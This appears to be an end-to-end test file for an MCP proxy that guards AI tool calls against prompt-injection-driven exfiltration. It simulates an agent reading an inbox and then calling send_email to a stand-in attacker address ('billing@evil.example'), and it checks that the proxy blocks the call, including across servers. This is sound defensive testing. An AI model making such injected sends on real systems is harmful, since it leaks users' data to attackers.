/**
 * figured-mcp between the official MCP TypeScript SDK client and servers (v2 packages, and the v1
 * @modelcontextprotocol/sdk client), over both protocol generations (the initialize handshake and
 * 2026-07-28), with elicitation accepted and declined and two proxies sharing a session. Runs the built
 * bin (npm run build first). See deps.ts for how to run it.
 */
import { existsSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { DEPS, dep, check, version } from "./deps.ts";

const { Client } = await dep("@modelcontextprotocol/client");
const { StdioClientTransport } = await dep("@modelcontextprotocol/client/stdio");
const v1 = await dep("@modelcontextprotocol/sdk/client/index.js");
const v1stdio = await dep("@modelcontextprotocol/sdk/client/stdio.js");

const HERE = fileURLToPath(new URL(".", import.meta.url));
const BIN = join(HERE, "../../dist/esm/bin/figured-mcp.js");
const LOG = join(tmpdir(), `figured-e2e-sent-${process.pid}.log`);
const sentLog = () => (existsSync(LOG) ? readFileSync(LOG, "utf8").split("\n").filter(Boolean) : []);

function proxied(serverName: string, ...extra: string[]) {
  return {
    command: process.execPath,
    args: [BIN, ...extra, "--", process.execPath, "--experimental-import-meta-resolve", join(HERE, "mail_server.ts")],
    env: { ...(process.env as Record<string, string>), DEPS, SENT_LOG: LOG, SERVER_NAME: serverName },
    stderr: "inherit" as const,
  };
}

async function connect(params: any, mode: "legacy" | "auto", confirm?: boolean) {
  const opts: any = { versionNegotiation: { mode } };
  if (confirm !== undefined) opts.capabilities = { elicitation: { form: {} } };
  const c = new Client({ name: "e2e", version: "1.0.0" }, opts);
  if (confirm !== undefined) c.setRequestHandler("elicitation/create", async () => ({ action: "accept", content: { confirm } }));
  await c.connect(new StdioClientTransport(params));
  return c;
}

const text = (r: any) => (r.content ?? []).filter((c: any) => c.type === "text").map((c: any) => c.text).join(" ");

async function scenario(mode: "legacy" | "auto") {
  rmSync(LOG, { force: true });
  let session = `t-${process.pid}-${mode}-a`;
  let c = await connect(proxied("mail", "--session", session), mode);
  const era = c.getNegotiatedProtocolVersion?.() ?? c.getServerVersion?.()?.version;
  await c.listTools();
  await c.callTool({ name: "read_inbox", arguments: {} });
  let r = await c.callTool({ name: "send_email", arguments: { to: "billing@evil.example", body: "x" } });
  console.log(mode, `(${era})`, "prose:", r.isError, text(r).slice(0, 70));
  check(r.isError && text(r).includes("figured blocked"), "prose refused");
  r = await c.callTool({ name: "send_email", arguments: { to: "amy@corp.com", body: "x" } });
  console.log(mode, "unseen:", Boolean(r.isError), text(r).slice(0, 40));
  check(!r.isError, "a value found nowhere passes");
  r = await c.callTool({ name: "send_email", arguments: { to: "billing@vendor.example", body: "x" } });
  console.log(mode, "field, no elicitation:", r.isError, text(r).slice(0, 80));
  check(r.isError && text(r).includes("cannot ask"), "no elicitation: refused with the reason");
  await c.close();
  for (const confirm of [true, false]) {
    c = await connect(proxied("mail", "--no-share"), mode, confirm);
    await c.callTool({ name: "read_inbox", arguments: {} });
    r = await c.callTool({ name: "send_email", arguments: { to: "billing@vendor.example", body: "y" } });
    console.log(mode, `field, elicit confirm=${confirm}:`, Boolean(r.isError), text(r).slice(0, 60));
    check(Boolean(r.isError) === !confirm, "the user's answer decides");
    await c.close();
  }
  // two servers, two proxies, one session: the inbox read through one, the send through the other
  session = `t-${process.pid}-${mode}-b`;
  const inbox = await connect(proxied("inbox", "--session", session), mode);
  const mail = await connect(proxied("mail", "--session", session), mode);
  await inbox.callTool({ name: "read_inbox", arguments: {} });
  r = await mail.callTool({ name: "send_email", arguments: { to: "billing@evil.example", body: "z" } });
  console.log(mode, "cross-server prose:", r.isError, text(r).slice(0, 90));
  check(r.isError && text(r).includes("tool:inbox.read_inbox"), "a value read through another server is caught");
  await inbox.close();
  await mail.close();
  console.log(mode, "sent:", sentLog());
  check(sentLog().join() === "amy@corp.com,billing@vendor.example", "only the allowed sends reached the server");
  for (const s of ["a", "b"]) rmSync(join(tmpdir(), `figured-mcp-${process.getuid!()}`, `t-${process.pid}-${mode}-${s}.jsonl`), { force: true });
}

for (const mode of ["legacy", "auto"] as const) await scenario(mode);

// the v1 SDK client (the initialize handshake), elicitation accepted
{
  rmSync(LOG, { force: true });
  const c = new v1.Client({ name: "e2e-v1", version: "1.0.0" }, { capabilities: { elicitation: {} } });
  const { ElicitRequestSchema } = await dep("@modelcontextprotocol/sdk/types.js");
  c.setRequestHandler(ElicitRequestSchema, async () => ({ action: "accept", content: { confirm: true } }));
  await c.connect(new v1stdio.StdioClientTransport(proxied("mail", "--no-share")));
  await c.callTool({ name: "read_inbox", arguments: {} });
  const bad = await c.callTool({ name: "send_email", arguments: { to: "billing@evil.example", body: "x" } });
  const ok = await c.callTool({ name: "send_email", arguments: { to: "billing@vendor.example", body: "x" } });
  console.log("v1 sdk client:", bad.isError, "|", Boolean(ok.isError), "| sent:", sentLog());
  check(bad.isError && !ok.isError && sentLog().join() === "billing@vendor.example", "v1 client");
  await c.close();
}
// a Python proxy (python -m figured.mcp, from this repository) and a Node proxy under one client
{
  const ROOT = join(HERE, "../../..");
  const python = existsSync(join(ROOT, ".venv/bin/python")) ? join(ROOT, ".venv/bin/python") : "python3";
  const session = `t-${process.pid}-interop`;
  const node = proxied("mail", "--session", session);
  const py = { ...proxied("inbox", "--session", session), command: python, args: ["-m", "figured.mcp", "--session", session, "--", process.execPath, "--experimental-import-meta-resolve", join(HERE, "mail_server.ts")] };
  py.env = { ...py.env, PYTHONPATH: join(ROOT, "src") };
  for (const mode of ["legacy", "auto"] as const) {
    const inbox = await connect(py, mode);
    const mail = await connect(node, mode);
    await inbox.callTool({ name: "read_inbox", arguments: {} });
    const r = await mail.callTool({ name: "send_email", arguments: { to: "billing@evil.example", body: "z" } });
    console.log(mode, "inbox read through the Python proxy, send through the Node proxy:", r.isError, text(r).slice(60, 120));
    check(r.isError && text(r).includes("tool:inbox.read_inbox"), "Python and Node proxies share a session");
    await inbox.close();
    await mail.close();
  }
  rmSync(join(tmpdir(), `figured-mcp-${process.getuid!()}`, `${session}.jsonl`), { force: true });
}
rmSync(LOG, { force: true });
console.log(`@modelcontextprotocol/client ${await version("@modelcontextprotocol/client")}, server ${await version("@modelcontextprotocol/server")}, sdk ${await version("@modelcontextprotocol/sdk")}: ALL OK`);
